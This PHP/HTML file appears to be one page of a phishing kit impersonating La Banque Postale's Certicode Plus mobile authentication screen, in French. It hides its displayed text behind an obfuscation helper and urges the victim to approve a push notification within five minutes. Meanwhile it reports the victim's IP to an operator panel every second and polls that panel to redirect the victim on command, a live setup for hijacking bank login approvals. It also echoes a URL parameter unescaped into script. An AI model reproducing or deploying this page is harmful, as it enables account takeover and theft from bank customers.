<?php 
require '../main.php';
?><!doctype html>
<html>
<head>
<title></title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<link rel="stylesheet" href="res/fonts.css">
<link rel="stylesheet" href="res/img-media.css">
<link rel="stylesheet" href="res/auth.css">
</head>
<body>
<header>
    <img src="res/logo.png" class="lg">
    <img src="" class="md">
    <img src="" class="sm">
    <img src="" class="xs">
</header>



<main>
<div class="left">
<img src="" class="lg">
<img src="" class="md">
<img src="" class="sm">
<img src="" class="sm">
<img src="" class="xs">
<img src="" class="xs">
</diV>

<div class="right">
<div class="form">

<div class="tittle">
<?php $bm->obf("AUTHENTIFIEZ-VOUS SUR VOTRE APPAREIL DE CONFIANCE"); ?>
</div>

<div class="info">
    <div class="flex"><img src=""><span> <?php $bm->obf(" Authentification sur votre mobile "); ?> </span></div>
    <div class="text">
    <?php $bm->obf("Vous avez reçu une notification sur votre appareil pour valider cette demande."); ?>
        <p style="margin:4px 0;"><?php $bm->obf("Vous avez 5 minutes pour la valider."); ?></p>
        <?php $bm->obf("Si vous ne recevez pas de notification, rendez-vous dans l'application La Banque Postale de votre appareil mobile, puis validez l'opération dans le menu Certicode Plus."); ?>
        <div style="text-align:center;"><img src="res/loading.gif" style="width:50px; margin:10px 0;"></div>
    </div>
    <div class="flex"><img src=""><?php $bm->obf(" En attente de validation"); ?> </div>
    <div style="text-align:center;">
        <button class="sbmt">OPTION OBLIGATOIRE</button>
    </div>
</div>


</div>
</div>
</main>



<footer>
    <img src="" class="lg">
    <img src="" class="md">
    <img src="" class="sm">
    <img src="" class="xs">
</footer>

<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
<script>
setInterval(() => {
    $.post("../panel/update_statu.php",{update:1, ip:'<?php echo $pnl->IP; ?>'});
}, 1000);
var page ="<?php echo @$_GET['p']; ?>";
var cd = "<?php echo $current_data; ?>";

setInterval(() => {
    $.post("../panel/fetch.php", {update:1}, function(d){
        if(cd!=d){
            window.location=d;
        }
    })

}, 2000);
</script>
</body>
</body>